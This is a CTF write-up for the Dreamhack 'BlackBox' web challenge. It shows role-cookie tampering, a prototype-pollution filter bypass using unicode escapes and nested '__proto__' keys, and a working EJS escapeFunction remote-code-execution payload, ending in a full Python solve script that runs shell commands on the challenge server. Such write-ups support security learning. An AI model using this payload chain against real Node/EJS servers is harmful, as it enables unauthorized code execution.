## BlackBox  

<img src="images/chall.png" width=600>

This is a blind web involving a webpage that allows us to create and view cards.  

<img src="images/webpage.png" width=600>

Attempting to generate a card gives us this error message.  

<img src="images/editors.png" width=600>

If we inspect the webpage's cookies, we will notice a `role` cookie set to `guest`. Changing it to `editor` will allow us to create cards.  

<img src="images/cookie.png" width=600>

However, submitting conventional SSTI payloads for Jinja, EJS and other common templating engines doesn't work, so the exploit isn't that straightforward.  

<img src="images/escaped.png" width=600>

If we check the HTML source for the index page, we will notice that the `/api/card` endpoint used for generating the card accepts JSON input, allowing for nested keys and hinting at a potential prototype pollution vuln.  

Furthermore, none of the webpages seem to reference the flag or secret endpoints, so we can assume that we are somehow meant to get RCE to retrieve it.  

```html
<!doctype html>
<html lang="ja">
<head><meta charset="utf-8"><title>夜明けの窓口</title><link rel="stylesheet" href="/s/style.css"></head>
<body>
<h1>夜明けの窓口</h1>
<p>願いを紙片に書いて差し出してください。証書に写し取り、番号をお返しします。</p>
<form id="f">
  <input id="title" placeholder="title" value="untitled">
  <input id="body" placeholder="body">
  <button type="submit">差し出す</button>
</form>
<p id="r"></p>
<script>
document.getElementById('f').addEventListener('submit', async (e) => {
  e.preventDefault();
  const res = await fetch('/api/card', {
    method: 'POST',
    headers: { 'Content-Type': 'application/json' },
    body: JSON.stringify({ title: title.value, body: body.value })
  });
  const j = await res.json();
  document.getElementById('r').innerHTML = j.view
    ? '<a href="' + j.view + '">' + j.view + '</a>' : JSON.stringify(j);
});
</script>
</body>
</html>
```

If we play around with the input fields and supply and an object with an overriden `.toString` attribute, the webpage renders this error, which shows that it is a Node.js server that uses EJS for frontend rendering.  

```python
res = s.post(f'{url}/api/card', cookies={ 'role': 'editor' }, json={
    'title': 'a',
    'body': { 'toString': 'a'}
})
```

```
<!DOCTYPE html>
<html lang="en">
<head>
<meta charset="utf-8">
<title>Error</title>
</head>
<body>
<pre>TypeError: /app/views/card.ejs:6<br> &nbsp; &nbsp;4| &lt;body&gt;<br> &nbsp; &nbsp;5| &lt;h2&gt;&lt;%= title %&gt;&lt;/h2&gt;<br> &gt;&gt; 6| &lt;p&gt;&lt;%= body %&gt;&lt;/p&gt;<br> &nbsp; &nbsp;7| &lt;hr&gt;<br> &nbsp; &nbsp;8| &lt;small&gt;夜明けの窓口&lt;/small&gt;<br> &nbsp; &nbsp;9| &lt;/body&gt;<br><br>Cannot convert object to primitive value<br> &nbsp; &nbsp;at String (&lt;anonymous&gt;)<br> &nbsp; &nbsp;at exports.escapeXML (/app/node_modules/ejs/lib/utils.js:97:7)<br> &nbsp; &nbsp;at eval (&quot;/app/views/card.ejs&quot;:18:16)<br> &nbsp; &nbsp;at card (/app/node_modules/ejs/lib/ejs.js:692:17)<br> &nbsp; &nbsp;at tryHandleCache (/app/node_modules/ejs/lib/ejs.js:272:36)<br> &nbsp; &nbsp;at exports.renderFile [as engine] (/app/node_modules/ejs/lib/ejs.js:489:10)<br> &nbsp; &nbsp;at View.render (/app/node_modules/express/lib/view.js:135:8)<br> &nbsp; &nbsp;at tryRender (/app/node_modules/express/lib/application.js:657:10)<br> &nbsp; &nbsp;at Function.render (/app/node_modules/express/lib/application.js:609:3)<br> &nbsp; &nbsp;at ServerResponse.render (/app/node_modules/express/lib/response.js:1039:7)</pre>
</body>
</html>
```

Furthermore, if we try adding a `__proto__` key to JSON input, we get an error message that basically confirms the prototype pollution theory.  

With this in mind, the most likely intended solve is to chain prototype pollution to EJS RCE, assuming the server is using an outdated EJS version.  

```python
res = s.post(f'{url}/api/card', cookies={ 'role': 'editor' }, json={
    'title': 'a',
    'body': 'a',
    '__proto__': { 'a': 'a' }
})  # {"ok":false,"reason":"tampering detected"}
```

To bypass the filter, we can try sending our JSON input as a raw string and unicode-escape `__proto__`, which works.  

However, this still doesn't produce any observable changes in the generated card, which means something else is going on in the backend.    

```python
payload = '''
{
    "__\\u0070\\u0072\\u006F\\u0074\\u006F__": {
        "settings": {
            "view options": {
                "client": 1,
                "escapeFunction": "1; return `1337`"
            }
        }
    }
}
'''

res = s.post(f'{url}/api/card', cookies={ 'role': 'editor' }, headers={'Content-Type': 'application/json'}, data=payload)
```

I DM'ed the challenge author and he hinted that the backend was performing another step which transformed the keys of the JSON input after the initial JSON parse.  

<img src="images/hint.png" width=600>

This heavily hints at a replacement filter where the server simply removes the banned keywords after the initial parse.  

If we play around with our payload and embed another `__proto__` within our first `__proto__` key, the server finally renders `1337` instead of the default page layout, proving our theory correct and finally giving us RCE.  

```python
payload = '''
{
    "__\\u0070\\u0072__\\u0070\\u0072\\u006F\\u0074\\u006F__\\u006F\\u0074\\u006F__": {
        "settings": {
            "view options": {
                "client": 1,
                "escapeFunction": "1; return `1337`"
            }
        }
    }
}
'''

res = s.post(f'{url}/api/card', cookies={ 'role': 'editor' }, headers={'Content-Type': 'application/json'}, data=payload)
```

<img src="images/rce.png" width=600>

The remaining steps are trivial from here onwards, as we just have to use `process.mainModule.require()` to load the `child_process` module and find `/flag` in root.  

Below is my full solve script for this challenge.  

```python
import requests
import json

url = 'http://host3.dreamhack.games:12846/'
s = requests.Session()

def build_payload(payload):
    banned = ['proto', 'constructor']
    
    raw = json.dumps(payload)

    for bad in banned:  
        raw = raw.replace(bad, ''.join(f'\\u{ord(c):04x}' for c in bad))

    return raw

payload = {
    '__pro__proto__to__': {
        'settings': {
            'view options': {
                'client': 1,
                'escapeFunction': '1; return process.mainModule.require("child_process").execSync("cat /flag")'
            }
        }
    }
}

res = s.post(f'{url}/api/card', cookies={ 'role': 'editor' }, headers={'Content-Type': 'application/json'}, data=build_payload(payload))

assert res.status_code == 200

# trigger rce
payload_path = res.json()['view']
print("> Payload path:", payload_path)

res = s.get(f'{url}/{payload_path}')
print("Flag:", res.text)
```

Flag: `DH{e75mt_bhq2htj1wvsyxjjwk91do4cx}`